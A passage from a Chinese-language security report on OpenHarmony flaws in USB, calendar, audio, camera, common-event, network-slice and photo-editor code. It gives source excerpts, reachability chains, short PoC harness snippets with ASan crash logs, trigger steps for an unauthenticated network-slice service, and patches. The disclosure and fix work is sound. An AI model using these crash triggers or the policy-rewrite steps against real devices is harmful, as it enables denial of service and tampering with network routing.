- **严重程度**：Medium（5.1）。读取已释放内存（非写入），后果是日志内容不可信；该块被重新分配后可能读到非法页导致 samgr 崩溃。不构成提权。

### 5. 修复建议

```c
if (VECTOR_Add(&(g_server.sysCapabilitys), impl) == INVALID_INDEX) {
    HILOG_ERROR(HILOG_MODULE_SAMGR, "system capability %s register failed!", impl->name);
    SAMGR_Free(impl);          /* 先记录，再释放 */
    continue;
}
```

补丁见 `cases/samgr_lite_syscap_uaf/patch.diff`（镜像 `patches/samgr_lite_syscap_uaf.patch`）。

---

## usbfn-cfgmgr-registerprop-null-deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | drivers/peripheral/usb（USB Device DDK） |
| 源码文件 | usb/ddk/device/src/usbfn_cfg_mgr.c |
| 关键行号 | `UsbFnCfgMgrCheckRegist` 1241-1262；`UsbFnCfgMgrRegisterProp` 1273-1281 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476（空指针解引用）/ CWE-401（内存泄漏） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 公开 DDK 接口，用户态 IOCTL 可达；必然空指针写导致驱动域崩溃 |

```c
static int32_t UsbFnCfgMgrCheckRegist(..., struct UsbFnCfgPropMgr *fnCfgPropMgr)  // 1241 一级指针
{
    if (isRegist != 0) {
        ...
        fnCfgPropMgr = UsbfnCfgMgrFindPropMgr(intf, registInfo->name);   // 1248 只改本地副本
    } else {
        fnCfgPropMgr = UsbFnMemCalloc(sizeof(struct UsbFnCfgPropMgr));   // 1255 同上
    }
    return HDF_SUCCESS;
}

int32_t UsbFnCfgMgrRegisterProp(const struct UsbFnInterface *intf, const struct UsbFnRegistInfo *registInfo)
{
    struct UsbFnCfgPropMgr *fnCfgPropMgr = NULL;                                    // 1273
    ...
    int32_t ret = UsbFnCfgMgrCheckRegist(intf, registInfo, isDevProp, isRegist, fnCfgPropMgr);  // 1276 传值
    if (ret != HDF_SUCCESS) { ... return HDF_FAILURE; }
    fnCfgPropMgr->isDevProp = isDevProp;                                            // 1281 解引用 NULL
}
```

### 2. 漏洞详细描述

C 按值传参：被调方 `fnCfgPropMgr = ...` 改的是自己的副本，调用方仍然拿到 `NULL`。`UsbFnCfgMgrCheckRegist` 返回 `HDF_SUCCESS` 的两条路径（查找已注册对象、新分配对象）在返回前都只改了本地副本，因此**走到 1281 的每一条路径上指针都是 NULL**——必然空指针写，不是"可能"。

旁证：同文件 `UsbFnCfgMgrSetProp`（1397 行起）直接在调用方自己做查找、不指望 helper 回填；这个函数却把查找/分配整体交给 helper，再指望它把结果传回来。

**可达性**（逐层已核）：

| 层级 | 位置 | 说明 |
|---|---|---|
| 触发 | `gadget/function/acm/cdcacm.c:918` | `case USB_SERIAL_REGIST_PROP:` IOCTL 分支 |
| → | `cdcacm.c:888` | `UsbSerialRegistProp` 从 SBuf 读 `propName`/`propValue` 后调 `UsbFnRegistInterfaceProp` |
| → | `usbfn_sdk_if.c:230-236` | `UsbFnRegistInterfaceProp` → `UsbFnCfgMgrRegisterProp` |
| → | `usbfn_cfg_mgr.c:1276` | 按值传 `fnCfgPropMgr`（NULL） |
| → | `usbfn_cfg_mgr.c:1281` | `fnCfgPropMgr->isDevProp` 写入 0x88 偏移 → 崩溃 |

`propName` / `propValue` 来自 `HdfSbufReadString(data)`，即用户态下发、长度内容不受驱动控制。

### 3. PoC 源代码

```c
/* 等价 ASan harness：5 个函数逐字取自 usbfn_cfg_mgr.c
   (IsPropRegisted / IsDevDescProp / UsbfnCfgMgrFindPropMgr / CheckRegist / RegisterProp) */
ri.name = "myProp";  ri.value = "1";        // 非设备描述符属性 -> isRegist=0 -> calloc 分支
UsbFnCfgMgrRegisterProp(iface, &ri);        // 1276 传值 -> 1281 写 NULL+0x88
```

完整驱动见 `cases/usbfn_cfgmgr_registerprop_null_deref/poc.c`，脚本见 `tools/harness/repro/usbfn_cfg/build.sh`。

**运行结果（2026-12-15，等价 ASan）**：

```
trigger: [run] UsbFnCfgMgrRegisterProp(name=myProp value=1)
         ERROR: AddressSanitizer: SEGV on unknown address 0x000000000088
         WRITE memory access；栈顶 UsbFnCfgMgrRegisterProp extracted.inc:94
         （即 usbfn_cfg_mgr.c:1281，0x88 = isDevProp 字段偏移）   -> trigger_exit=1
control: name=NULL 命中前置守卫 -> returned -1, control_exit=0
```

**层级为「等价 ASan」**：5 个函数逐字取自 OH 源文件，DList 定义取自 `hdf_dlist.h`，HDF_LOGE / UsbFnMemCalloc 为替身；未在真机驱动域运行。

### 4. 影响分析

- **影响模块**：`drivers/peripheral/usb` 的 USB Device DDK（`usbfn_cfg_mgr`）。
- **影响功能**：USB 串口（CDC-ACM）属性注册通道 `USB_SERIAL_REGIST_PROP`；该公开 API `UsbFnRegistInterfaceProp` 整体不可用。
- **影响版本**：v5.1 / v6.0 / v7.0 / master 在位（v4.1、v5.0 为内联写法未受影响）。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。驱动域空指针写 → 崩溃；另有每次调用泄漏一个 `UsbFnCfgPropMgr` 对象（列表唯一插入点永远到不了）。

### 5. 修复建议

把出参改为二级指针（与同文件 `AudioUsbFeatureCtlInit(..., struct AudioKcontrol **kcontrol, ...)` 的写法对齐），调用处传 `&fnCfgPropMgr`：

```c
static int32_t UsbFnCfgMgrCheckRegist(..., struct UsbFnCfgPropMgr **fnCfgPropMgr)
{
    ...
    *fnCfgPropMgr = UsbfnCfgMgrFindPropMgr(intf, registInfo->name);
    if (*fnCfgPropMgr == NULL) { ... }
    ...
}
int32_t ret = UsbFnCfgMgrCheckRegist(intf, registInfo, isDevProp, isRegist, &fnCfgPropMgr);
```

补丁见 `cases/usbfn_cfgmgr_registerprop_null_deref/patch.diff`（镜像 `patches/usbfn_cfgmgr_registerprop_null_deref.patch`）。

---

## calendar-cj-eventfree-invalid-free

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | applications/standard/calendardata |
| 源码文件 | calendarmanager/cj/src/cj_calendar.cpp |
| 关键行号 | `CArrEventfree` 262-302（`free(&arr.head[i])` 在 300）；`VectorToCArrEvents` 347-369（L354 malloc、L359 提前设 size） |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-416（释放后使用）/ CWE-590（释放非堆起始地址） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:H/PR:N/UI:N/S:U/C:N/I:N/A:H` = 5.1） |
| 评级依据 | `free(&arr.head[i])` 按元素地址释放 + `size` 提前置 N；错误分支触发，影响限于应用进程 |

```c
CArrEvents CJCalendar::VectorToCArrEvents(std::vector<Event> &events, int32_t* errcode)
{
    arr.head = static_cast<CEvent *>(malloc(sizeof(CEvent) * events.size()));   // 354 整块分配
    ...
    arr.size = static_cast<int64_t>(events.size());          // 359 先置满
    for (size_t i = 0; i < events.size(); i++) {
        memset_s(&arr.head[i], sizeof(arr.head[i]), 0, sizeof(arr.head[i]));
        *errcode = EventToCArrEvent(arr.head[i], events[i]);
        if (*errcode != CJ_OK) { return arr; }               // 失败时 size=N、后段未初始化
    }
}

void CJCalendar::CArrEventfree(CArrEvents arr)
{
    for (int64_t i = 0; i < arr.size; i++) {
        ...
        free(&arr.head[i]);                                  // 300 释放元素地址
    }
}
```

### 2. 漏洞详细描述

`&arr.head[i]` 等于 `arr.head + i * sizeof(CEvent)`，只有 i==0 时才等于 `malloc` 返回的指针。

| i | `&arr.head[i]` | 后果 |
|---|---|---|
| 0 | == `arr.head` | 合法地址，但把**整块**释放了 |
| 1 | `arr.head + sizeof(CEvent)` | 读已释放元素（UAF），对字段再 `free` |

叠加第二层：`size` 在初始化循环**之前**就置成 N；`EventToCArrEvent` 失败返回时后段元素（i+1..N-1）根本没被 `memset_s` 过，是原始堆内容（CWE-457）。清理循环对它们逐个判空并 `free`。

**触发路径**（一个调用点）：
`FfiOHOSCalendarGetEvents`（calendar_manager_ffi.cpp:110）→ `CJCalendar::GetEvents`（464）→ `*errcode != 0` → `CArrEventfree`（484）。`*errcode` 非零来自 `EventToCArrEvent` 的成块分配失败（attendee / reminderTime / recurrenceRule 数组）。

**如实说明**：日常路径不可达，需要一次成块分配失败；`N >= 2` 才暴露（`N == 1` 时首轮 `free(arr.head)` 恰好合法）。一旦进入，失败处理本身就把「内存不足」升级成「堆破坏」。

### 3. PoC 源代码

```c
/* 等价 ASan harness：CArrEventfree / CArrAttendeeFree / CRecurrenceRuleFree 逐字取自 cj_calendar.cpp L225-302 */
CArrEvents arr;
arr.head = malloc(sizeof(CEvent) * 2);      // 与 VectorToCArrEvents 的失败路径同形：size 已置满
memset(arr.head, 0, sizeof(CEvent) * 2);
arr.size = 2;
cal.CArrEventfree(arr);                     // i=0 free(arr.head) 整块；i=1 读 arr.head[1].title
```

完整驱动见 `cases/calendar_cj_eventfree_invalid_free/poc.c`（C++ 源，`c++ -x c++` 编译），脚本 `tools/harness/repro/calendar_cj/build.sh`。

**运行结果（2026-12-15，等价 ASan）**：

```
trigger: [run] CArrEventfree(size=2, arr.head=0x516000000080)
         ERROR: AddressSanitizer: heap-use-after-free on address 0x5160000001d0
         READ of size 8；偏移 336 = CEvent[1].title（元素 304 + title 偏移 32）
         freed by ... CArrEventfree（i=0 的 free(&arr.head[0])）          -> trigger_exit=1
control: size=1 -> free(arr.head) 合法，返回                                -> control_exit=0
```

**层级为「等价 ASan」**：三个清理函数逐字取自 OH；输入按失败路径返回时的状态构造（size=N、元素清零），未驱动 `VectorToCArrEvents` 全流程（依赖日历 Event 类）。

### 4. 影响分析

- **影响模块**：`applications/standard/calendardata` 的 CJ FFI 桥接层（`calendarmanager/cj`）。
- **影响功能**：`FfiOHOSCalendarGetEvents` 的错误清理路径；正常路径下 `CArrEvents` 也无人释放（FFI 无对应 free 导出）→ 泄漏。
- **影响版本**：v6.0、v7.0、master 在位；v4.1 / v5.0 / v5.1 无 `cj` 目录（CJ 桥接层 6.0 引入）→ 未受影响。
- **严重程度**：Medium（5.1）。堆元数据破坏 / 崩溃，限于调用应用进程，不构成提权。

### 5. 修复建议

```c
/* CArrEventfree：删掉循环内的 free(&arr.head[i])，改为循环外释放整块 */
        CRecurrenceRuleFree(arr.head[i].recurrenceRule);
    }
    free(arr.head);
}

/* VectorToCArrEvents：size 只在成功后落定；失败时收敛为已初始化元素数 */
        for (size_t i = 0; i < events.size(); i++) {
            ...
            if (*errcode != CJ_OK) {
                arr.size = static_cast<int64_t>(i);
                return arr;
            }
        }
        arr.size = static_cast<int64_t>(events.size());
```

补丁见 `cases/calendar_cj_eventfree_invalid_free/patch.diff`（镜像 `patches/calendar_cj_eventfree_invalid_free.patch`）。

---

## audio-usb-mixer-buildunitctl-null-deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | drivers/hdf_core（HDF 音频 USB 驱动） |
| 源码文件 | framework/model/audio/usb/src/audio_usb_mixer.c |
| 关键行号 | `UsbBuildMixerUnitCtlInitKcontrol` 1647-1659；`AudioUsbBuildMixerUnitCtl` 1661-1714（L1698 调用 / L1699 解引用） |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 必然空指针读；触发为 USB 音频设备描述符中的 MIXER UNIT，驱动域崩溃 |

```c
static void UsbBuildMixerUnitCtlInitKcontrol(struct AudioKcontrol *kcontrol, struct UsbMixerElemInfo *mixElemInfo)
{
    kcontrol = &g_usbFeatureUnitCtl;                    // 1649 只改本地副本
    kcontrol->name = (char *)OsalMemCalloc(KCTL_NAME_LEN);
    ...
    DListHeadInit(&kcontrol->list);
}

static void AudioUsbBuildMixerUnitCtl(...)
{
    struct AudioKcontrol *kcontrol = NULL;              // 1666
    ...
    UsbBuildMixerUnitCtlInitKcontrol(kcontrol, mixElemInfo);            // 1698 按值
    len = AudioUsbCheckMappedName(map, kcontrol->name, KCTL_NAME_LEN);  // 1699 解引用 NULL
```

### 2. 漏洞详细描述

`kcontrol` 是 `struct AudioKcontrol *` 初值 NULL；按值传给 helper 后被调方把**形参**重指向全局对象，调用方仍拿到 NULL，紧接着 `kcontrol->name` 就是对 NULL 的解引用。

同文件对照：`AudioUsbFeatureCtlInit(..., struct AudioKcontrol **kcontrol, ...)`（L1367）用二级指针 `*kcontrol = &g_usbFeatureUnitCtl`，调用方（L1495）随即 `if (ret != HDF_SUCCESS || kcontrol == NULL)` 复检——两份实现面向同一个全局对象，mixer 版是把 `**` 降成 `*`、丢了 `&`。

**可达性**（逐层）：

| 层级 | 位置 | 说明 |
|---|---|---|
| 触发 | `audio_usb_codec_ops.c:34` | `AudioUsbCreateMixer()`，HDF 音频 codec 设备初始化 |
| → | `audio_usb_mixer.c:2067` | `AudioUsbMixerControls()` 遍历接口描述符 |
| → | `AudioUsbParseUnit` → `AudioUsbParseMixerUnit` | MIXER UNIT（0x0004/0x2004）分支 |
| → | `AudioUsbBuildMixerUnitCtl` | L1698 → L1699 崩溃 |

L1673 的 `map` 守卫不拦：`state->map` 被 memset 清零 → `AudioUsbFindMap(NULL,…)` 返回 NULL → 条件为假，继续往下走。描述符来自外部 USB 设备。

### 3. PoC 源代码

```c
/* 等价 ASan harness：两个函数逐字取自 audio_usb_mixer.c L1647-1714 */
struct AudioKcontrol *kcontrol = NULL;          /* 与被调函数入口同形 */
...
AudioUsbBuildMixerUnitCtl(&state, desc, &param, 1, NULL);
   // → UsbBuildMixerUnitCtlInitKcontrol(NULL, info) 返回后 kcontrol 仍是 NULL
   // → len = AudioUsbCheckMappedName(map, kcontrol->name, ...)  → SEGV
```

完整驱动见 `cases/audio_usb_mixer_buildunitctl_null_deref/poc.c`，脚本 `tools/harness/repro/audio_usb_mixer/build.sh`（-O0 编译：-O1 下桩被内联会把 `kcontrol->name` 的加载优化掉）。

**运行结果（2026-12-15，等价 ASan）**：

```
trigger: [run] AudioUsbBuildMixerUnitCtl numOuts=1 itemChannels=2
         ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000
         READ memory access；栈顶 AudioUsbBuildMixerUnitCtl extracted.inc:54
         （= audio_usb_mixer.c:1699 的 kcontrol->name 行）  -> trigger_exit=1
control: 直接调 helper：k before=(nil) -> k after=(nil) (still NULL)，exit 0
```

**层级为「等价 ASan」**：两个函数逐字取自 OH；结构体按源文件复制，OSAL / audio core 为桩；未在真机驱动域运行。

### 4. 影响分析

- **影响模块**：`drivers/hdf_core` 的音频 USB 驱动（HDF usb audio）。
- **影响功能**：带 MIXER UNIT 描述符的 USB 音频设备建卡流程；`AudioUsbBuildMixerUnitCtl` 必然空指针读 → 驱动域崩溃。
- **影响版本**：v5.0 / v5.1 / v6.0 / v7.0 / master 在位；v4.1 为内联写法未受影响。
- **严重程度**：Medium（5.5）。属拒绝服务 / 稳定性缺陷，不是越权或内存破坏。

### 5. 修复建议

```c
static void UsbBuildMixerUnitCtlInitKcontrol(struct AudioKcontrol **kcontrol,
                                             struct UsbMixerElemInfo *mixElemInfo)
{
    *kcontrol = &g_usbFeatureUnitCtl;
    (*kcontrol)->name = (char *)OsalMemCalloc(KCTL_NAME_LEN);
    ...
}
/* 调用处 */
UsbBuildMixerUnitCtlInitKcontrol(&kcontrol, mixElemInfo);
```

补丁见 `cases/audio_usb_mixer_buildunitctl_null_deref/patch.diff`（镜像 `patches/audio_usb_mixer_buildunitctl_null_deref.patch`）。

---

## comevent-cj-setdataparameters-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/notification/common_event_service |
| 源码文件 | interfaces/kits/cj/src/parameter_parse.cpp |
| 关键行号 | `SetDataParameters` 第 160-165 行（循环 162、`head->key` 解引用 164） |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 本地 CJ FFI 入口，调用方可控 CArrParameters{head=NULL,size>0} 进入循环后对 head->key 解引用；影响限于调用进程 |

```cpp
void SetDataParameters(CArrParameters parameters, WantParams &wantP)   // parameter_parse.cpp:160
{
    for (int i = 0; i < parameters.size; i++) {
        auto head = parameters.head + i;          // head 本身从未判空
        auto key = std::string(head->key);        // 164：head->key 解引用（且 key 也不判空）
        ...
```

### 2. 漏洞详细描述

循环边界只取 `parameters.size`，`parameters.head` 未做判空。`CArrParameters` 是 CJ 结构体 `{CParameters *head; int64_t size;}`（`common_event_defination.h`），由调用方填充。传 `{head=NULL, size>0}` 时 `head = parameters.head + i` 为小地址，第 164 行 `head->key`（偏移 8）解引用即 SIGSEGV。

**可达性**：`CJ_PublishEventWithData`（`common_event_manager_ffi.cpp:504`，`extern "C"` 导出）→ `CommonEventManagerImpl::PublishEventWithData`（`common_event_manager_impl.cpp:37`）：

```cpp
if (options.parameters.size != 0) {
    WantParams wantP;
    SetDataParameters(options.parameters, wantP);   // 只判 size != 0
    want.SetParams(wantP);
}
```

即调用方只判 `size != 0`——正是进循环的条件。

**同族对照**：这是「CJ 数组字段 head 未判空」族在 common_event_service 上的第 10 个组件实例（udmf / ipc / kv / hiappevent / i18n / webview / bundle / rdb / os_account 之后）。与 os_account 那处相比还多一层：os_account 循环内有 `if (head->key == nullptr) continue;`，这里的 `head->key` 直接构造 `std::string`，key 为空同样会崩。

### 3. PoC 源代码

```c
static int32_t ival = 7;
static CParametersStub one = {0 /* I32_TYPE */, "k", &ival, 0};
void *head = &one;  long long size = 1;
if (trigger) { head = NULL; }              // {head=NULL, size=1}
int rc = set_params(head, size);           // → SetDataParameters → std::string(head->key) → SIGSEGV
```

完整客户端见 `cases/comevent_cj_setdataparameters_null_head/poc.c`。

**运行结果（2026-12-16，重建库）**：common_event_service 的 CJ 库本产品未产出。用树内 clang + musl sysroot 编译 OH 的 `parameter_parse.cpp`（未改一行），链 `libwant.z.so` / `libutils.z.so` / `libcesfwk_innerkits.z.so`，加 C-linkage shim：

```
trigger : head=NULL size=1  -> Segmentation fault (core dumped), run_exit=139
control : valid, size=1     -> returned=0, run_exit=0
control0: head=NULL size=0  -> returned=0, run_exit=0
```

gdb 崩溃 PC 落在 `libce_parse_rt.so` 内，`addr2line` 定位：

```
OHOS::CommonEventManager::SetDataParameters(CArrParameters, OHOS::AAFwk::WantParams&)
base/notification/common_event_service/interfaces/kits/cj/src/parameter_parse.cpp:164
```

即 `auto key = std::string(head->key);` 那一行。证据：`tools/harness/repro/common_event_cj/evidence/{trigger,control,control0,addr2line}.log`。**层级为「重建库（部分目标）」**。

### 4. 影响分析

- **影响模块**：`base/notification/common_event_service` 的 CJ FFI 层。
- **影响功能**：`CJ_PublishEventWithData` 的 `options.parameters` → WantParams 转换。
- **影响版本**：v5.0 / v5.1 / v6.0 / v7.0 / master 在位；v4.1 的 kits 只有 napi（无 cj 目录）→ 未引入。
- **严重程度**：Medium（5.5）。调用方进程内 SIGSEGV，不涉及跨进程或提权。

### 5. 修复建议

```cpp
void SetDataParameters(CArrParameters parameters, WantParams &wantP)
{
    if (parameters.size <= 0 || parameters.head == nullptr) {
        return;
    }
    for (int i = 0; i < parameters.size; i++) {
        auto head = parameters.head + i;
        if (head->key == nullptr) { continue; }
        ...
```

补丁见 `cases/comevent_cj_setdataparameters_null_head/patch.diff`（镜像 `patches/comevent_cj_setdataparameters_null_head.patch`）。

---

## camera-requestbuffer-null-deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | drivers/peripheral/camera（Camera HAL C 接口层 hdi_cif） |
| 源码文件 | camera/hal_c/hdi_cif/src/buffer_producer_wrapper.cpp |
| 关键行号 | `BufferProducerRequestBuffer` 第 30-69 行；取返回码第 50 行、解引用 `sb` 第 51 行 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 出参在失败路径不填充（`ProducerSurface::RequestBuffer` 返回错误时不动 `buffer`），返回码 `ret` 未参与判断即解引用 `sb`；影响 camera provider 进程 |

```cpp
OHOS::SurfaceError ret = producer->RequestBuffer(sb, fence, requestConfig);   // 50：失败时 sb 仍为 nullptr
BufferHandle* handle = sb->GetBufferHandle();                                 // 51：不经判断直接解引用
```

### 2. 漏洞详细描述

`RequestBuffer` 成功后才会写 `buffer` 出参：`ProducerSurface::RequestBufferLocked`（`producer_surface.cpp:180-193`）在 `ret != GSERROR_OK` 时直接 `return ret`，`buffer = retval.buffer` 在错误分支之后；`int32_t& fence` 重载（同文件 590-600 行）同样只置 `fence = -1` 后返回，不动 `buffer`。因此任何非 `SURFACE_ERROR_OK` 的返回都会让第 51 行的 `sb->GetBufferHandle()` 落在空指针上——`sptr::operator->()` 直接返回 `refs_`（`refbase.h:775-778`，无判空），`GetBufferHandle` 是 `SurfaceBuffer` 的纯虚成员（`surface_buffer.h:73`）。

`SURFACE_ERROR_NO_BUFFER`（producer 空闲队列为空）是相机取流管线的常见状态（同仓库 `stream_tunnel.cpp` 用循环重试、`dcamera_stream.cpp:214` 显式判 `surfaceBuffer == nullptr`），不是罕见故障分支。

**可达链**：`BufferProducerCIF.producer.RequestBuffer`（`camera_types_c_if.h:212`）→ `BufferProducerRequestBuffer`；`hdi_cif` 把 `OHOS::Surface` 包成 C 函数指针表交给 C 侧 camera HAL，C 侧 HAL 经 `StreamInfoCIF.producer` 调用；崩溃发生在与 hdi_cif 同进程的 camera provider。

### 3. PoC 源代码

```cpp
/* 等价 ASan harness：BufferProducerRequestBuffer（L30-69）逐字取自 OH 上游源文件 */
FakeSurfaceFail: RequestBuffer(...) 返回 SURFACE_ERROR_NO_BUFFER，不改 buffer 出参
BufferProducerRequestBuffer(&buf);   // L50 -> L51 sb 仍为空 -> 解引用
```

完整驱动见 `cases/camera_requestbuffer_null_deref/poc.c`，脚本见 `tools/harness/repro/camera_reqbuf/build.sh`。

**运行结果（2026-12-16，等价 ASan）**：

```
trigger: ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000 (READ)
         SUMMARY: AddressSanitizer: SEGV ... extracted.inc:23 in BufferProducerRequestBuffer
         （= 源文件 L51 的 sb->GetBufferHandle() 行）                 -> trigger_exit=1
control: RequestBuffer 成功并填充 sb -> returned 0, fd=9 width=640  -> control_exit=0
```

函数体与 `buffer_producer_wrapper.cpp` L30-69 逐行一致（gitee master，六分支同一文件 4113 字节）；harness 自写 `sptr`（`operator->` 行为取自 `refbase.h`）、`Surface` / `SurfaceBuffer` 声明与 `FakeSurface` 为其替身；**层级为「等价 ASan」**，未在真机/相机管线运行。

### 4. 影响分析

- **影响模块**：`drivers/peripheral/camera` 的 hdi_cif C 接口层。
- **影响功能**：相机流 `RequestBuffer`；free list 为空等返回错误时必然空指针读 → camera provider 崩溃，取流中断。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1、v5.0、v5.1、v6.0、v7.0、master 六分支同形在位（L50-51，`ret` 未判；六分支该文件逐字节一致）。
- **严重程度**：Medium（5.5）。进程崩溃 / 相机服务重启，不涉及提权或内存破坏。

### 5. 修复建议

```cpp
OHOS::SurfaceError ret = producer->RequestBuffer(sb, fence, requestConfig);
if (ret != OHOS::SURFACE_ERROR_OK || sb == nullptr) {
    return -1;
}
BufferHandle* handle = sb->GetBufferHandle();
```

补丁见 `cases/camera_requestbuffer_null_deref/patch.diff`（镜像 `patches/camera_requestbuffer_null_deref.patch`）。

---

## netmanager-ext-networkslice-missing-authz

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/netmanager_ext |
| 源码文件 | services/networkslicemanager/src/networkslice_stub.cpp（SA 8301，libnetworkslice_manager.z.so） |
| 关键行号 | 构造函数 32-48；`OnRemoteRequest` 50-67；处理函数 69-179 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-862（缺失授权） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:L` = 6.6） |
| 评级依据 | SA 8301 七个事务无调用者鉴别，本地进程可改写全网 URSP 策略；SELinux 域策略未核实，按 Medium 计 |

```cpp
NetworkSliceStub::NetworkSliceStub()
{
    memberFuncMap_[SET_NETWORKSLICE_UEPOLICY] = &NetworkSliceStub::OnSetNetworkSlicePolicy;   // 32-48
    ...   // 共 7 项，均为裸成员函数指针，无权限位
}

int32_t NetworkSliceStub::OnRemoteRequest(uint32_t code, MessageParcel &data, ...)
{
    std::u16string myDescripter = NetworkSliceStub::GetDescriptor();
    std::u16string remoteDescripter = data.ReadInterfaceToken();
    if (myDescripter != remoteDescripter) { return ...DESCRIPTOR_MISMATCH; }   // 只比对公开描述符
    auto itFunc = memberFuncMap_.find(code);
    if (itFunc != memberFuncMap_.end()) { return (this->*requestFunc)(data, reply); }   // 直接分发
    ...
}
```

### 2. 漏洞详细描述

OpenHarmony 的 SA 调用可在三处设闸门，该服务三层全空：

| 层 | 位置 | 现状 |
|---|---|---|
| SA 获取 | samgr `GetSystemAbility` / `sa_profile` schema | 不校验调用者；schema 无 `permission` 字段，任何进程可拿到 SA 8301 代理 |
| stub 分发表 | `networkslice_stub.cpp:32-48` | 7 个表项均为裸成员函数指针；无 `netmanager_base` 那种 `{Permission::…}` 声明 |
| 服务实现 | `services/networkslicemanager/` 16 个 `.cpp` | `CheckPermission` / `VerifyAccessToken` / `IsSystemCalling` / `IsSystemApp` 计数为 0 |

`OnRemoteRequest` 只比对接口描述符——`OHOS.NetManagerStandard.INetworksliceService` 是公开常量（`i_networkslice_service.h:28`），它区分“调哪个接口”，不区分“谁在调”。7 个事务中：

- `SET_NETWORKSLICE_UEPOLICY` → `OnSetNetworkSlicePolicy`（L69）：只校验 `0 < size <= 65535`，随后 `NetworkSliceService::SetNetworkSliceUePolicy`（`networkslice_service.cpp:188`）发布事件并重组 URSP，`UrspConfig::setUrspRules` 覆盖全网唯一的 `mUePolicyMap[plmn]`；
- `NETWORKSLICE_INIT_UEPOLICY` → 清空策略回初始态；
- `NETWORKSLICE_SETSASTATE` → 开关切片能力；
- `ALLOWEDNSSAI_RPT` / `EHPLMN_RPT` → 注入口电上报数据；
- `GETRSDBYDNN` / `GETRSDBYNETCAP` → 读策略。

预期调用方只有电话数据栈（`data_connection_manager.cpp:501`），但服务端没有做对应的调用者鉴别。

**影响边界（不夸大）**：未做运行时复现；SELinux 是否限制应用域访问该 SA 未核实（若存在 neverallow 类域隔离，可达性降到系统域内）；URSP 需按 3GPP TS 24.526 合法编码，解析失败会提前返回。因此本文只断言“缺失鉴权的服务面”，不下“任意应用可利用”的结论。

### 3. 触发条件与前提

1. 进程可调用 `GetSystemAbility(8301)` 并 IPC 到 netmanager 进程（SELinux 域策略未核实）；
2. 按公开描述符填 `WriteInterfaceToken`，直接向事务 `SET_NETWORKSLICE_UEPOLICY`（或 INIT / SETSASTATE）发送按 3GPP 编码的 URSP 字节；
3. 无需任何权限声明或用户交互。

### 4. 影响分析

- **影响模块**：`foundation/communication/netmanager_ext` 的网络切片 SA（8301）。
- **影响功能**：运营商 URSP 路由策略（全网唯一策略源）、切片开关、切片查询。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v5.1、v6.0、v7.0、master 在位；v4.1、v5.0 的 `services` 无 `networkslicemanager` 目录（SA 未引入）→ 未受影响。
- **严重程度**：Medium（6.6）。可改写其他应用的切片/DNN 选择或拒绝服务；不涉及内存破坏，未核 SELinux。

### 5. 修复建议

在 `OnRemoteRequest` 的 `memberFuncMap_` 分发前统一校验调用者（只放行电话数据栈），或改用带权限位的分发表：

```cpp
if (!NetworkSlicePermission::IsSystemCaller()) {
    return NETMANAGER_EXT_ERR_PERMISSION_DENIED;
}
```

或按 `netmanager_base` 的写法：写类事务声明 `Permission::CONNECTIVITY_INTERNAL`，读类声明 `Permission::GET_NETWORK_INFO`。本条仅给修改方向，未附可应用补丁（权限 API 接线需平台侧确认）。

---

## photos-imageeditor-format-string

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | applications/standard/photos（图库图片编辑器 SDK） |
| 源码文件 | imageEditor/common/src/main/cpp/sdk/src/Base/file/HmcDir.cpp |
| 关键行号 | `HmcRemoveDirTree` 第 78-114 行；造格式串 85-86 行、`snprintf` 96 行、递归 102 行 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-134（格式串） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:H/PR:L/UI:N/S:U/C:L/I:L/A:L` = 4.4） |
| 评级依据 | 目录路径被拼进 `snprintf` 的格式串；`%p` 泄漏指针、`%s` 重排路径、`%n` 可写内存；需路径含 `%`（上游来源未追到底） |

```cpp
/* HmcDir.cpp:78-96 */
INT32 HmcRemoveDirTree(const STRING &dir_path)
{
    ...
    char dir_name[PATH_MAX];
    char absolutePath[PATH_MAX];
    strncpy(dir_name, dir_path.c_str(), sizeof(dir_name)); dir_name[sizeof(dir_name)-1] = '\0';   // 85
    strncat(dir_name, "/%s", sizeof(dir_name) - strlen(dir_name) - 1);                            // 86 造出格式串

    ...
    while ((dirEntry = readdir(dir_info))) {
        if (strcmp(dirEntry->d_name, ".") != 0 && strcmp(dirEntry->d_name, "..") != 0) {
            snprintf(absolutePath, sizeof(absolutePath), dir_name, dirEntry->d_name);   // 96 dir_name 当格式串
            ...
            HmcRemoveDirTree(absolutePath);   // 102 递归：子目录名回流
```

### 2. 漏洞详细描述

